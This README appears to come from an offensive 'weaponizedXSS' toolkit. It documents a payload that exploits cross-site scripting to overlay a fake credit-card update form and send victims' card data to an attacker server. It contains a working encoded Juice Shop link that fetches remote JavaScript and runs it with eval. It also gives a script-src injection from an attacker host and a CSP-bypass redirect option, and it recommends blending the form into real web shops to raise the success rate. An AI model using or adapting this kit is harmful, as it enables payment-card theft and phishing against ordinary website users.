# [UNAUTHN/AUTHN] Credit Card Update Form (Phish)

<p align="justify">This payload adds HTML code as an overlay to the target web page (containing the XSS vulnerability). The code displays a Credit Card Update popup form. If blended in the application's context sufficiently, once they encounter such a prompt, most users have a (proven) tendency to blindly provide the requested information (i.e. results with a higher success rate, compared to standard phishing attacks).</p>

Typical use case scenarios:
* external network perspective (Internet)
  * B2C website
    * web shop
    * web support
    * web portal
    * public web
  * **NOTE**: if possible, leverage additional available functionality of the target web application to make the popup form appear (even) more convincing (e.g. using JavaScript, open the chat widget and display an appropriate phishing message to the victim user and display the form afterwards)

The payload (`phishCc.js`) supports the following options:

* no CSP bypass - issue AJAX request (i.e. perform client-side redirect for data exfiltration)

  ```
  ...
  const serverRedirect = false;
  ...
  ```

* CSP bypass - issue hard redirect (uses `redir.php`; i.e. perform server-side redirect for data exfiltration)

  ```
  ...
  const serverRedirect = true;
  ...
  ```

* run payload once - sets a cookie, once payload is executed (used to prevent further payload executions; i.e. popup appears only once)

  ```
  ...
  const runOnce = true;
  ...
  ```

## Live Example

* *(live example - OWASP Juice Shop - DOM XSS)*

    https://preview.owasp-juice.shop/#/search?q=%3Cimg%20src%20onerror%3D%22fetch(%27%2F%2Fraw.githubusercontent.com%2Flighthouseitsecurity%2FweaponizedXSS%2Frefs%2Fheads%2Fmain%2F02_advanced%2F03_chainedAttacks%2F01_xssPhishing%2F02_credCardPhishing%2FphishCcLiveExample.js%27).then(r%3D%3Er.text().then(t%3D%3Eeval(t)))%3B%22%3E

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

### Vulnerable Page

http://testphp.vulnweb.com/listproducts.php?cat=XSS_PAYLOAD_HERE

## Exploitation Steps

1. [setup exploit] adapt to target environment

    * change logo (image + displayed dimensions)
    * modify CSS (scenario dependent)
    * leverage any additional functionality (e.g. chat widget)

3. [setup exploit] change payload variable values (`phishCc.js`; `redir.php`)

    `attVpsPath` - exfiltration web server base URI with path (i.e. scheme + FQDN + port + path; use trailing slash)

    `attVpsPathinfoRedirect` - module for redirecting request

    `attVpsPathinfoExfilCc` - module for exfiltrating credit card data

    `serverRedirect` - use/do not use CSP bypass (`true`/`false`)

    `runOnce` - execute payload only once (`true`/`false`)

    `url` - exfiltration web server URL

4. [setup exploit] setup web server (to serve the payload/redirector)

5. [social engineering attack] victim user clicks link

    ```
    http://testphp.vulnweb.com/listproducts.php?cat=<script src=http://192.168.5.5/phishCc.js></script>
    ```

    * **NOTES**:
      * `testphp.vulnweb.com` - target site
      * `192.168.5.5` - web server hosting the payload

6. [social engineering attack] victim user provides requested information

    *(attacker obtains PII data)*

7. [post exploit] attacker leverages obtained PII data

## Screenshots

* **NOTE**: the screenshot covers steps 2 to 5 from the "Exploitation Steps" section

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_PII_exfil_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_PII_exfil_-_1-1.png">
    </picture>
  </kbd>
</p>

* [web browser rendering] Mozilla Firefox

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_web_browser_rendering_-_Mozilla_FireFox_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_web_browser_rendering_-_Mozilla_FireFox_-_1-1.png">
    </picture>
  </kbd>
</p>

* [web browser rendering] Google Chrome

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_web_browser_rendering_-_Google_Chrome_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_web_browser_rendering_-_Google_Chrome_-_1-1.png">
    </picture>
  </kbd>
</p>

* [web browser rendering] Microsoft Edge

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_web_browser_rendering_-_Microsoft_Edge_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/02_advanced/03_chainedAttacks/01_xssPhishing/02_credCardPhishing/01_screenshots/CredCard_phish_-_web_browser_rendering_-_Microsoft_Edge_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/8d47b495-6fef-4059-b3dc-aaa31655a748
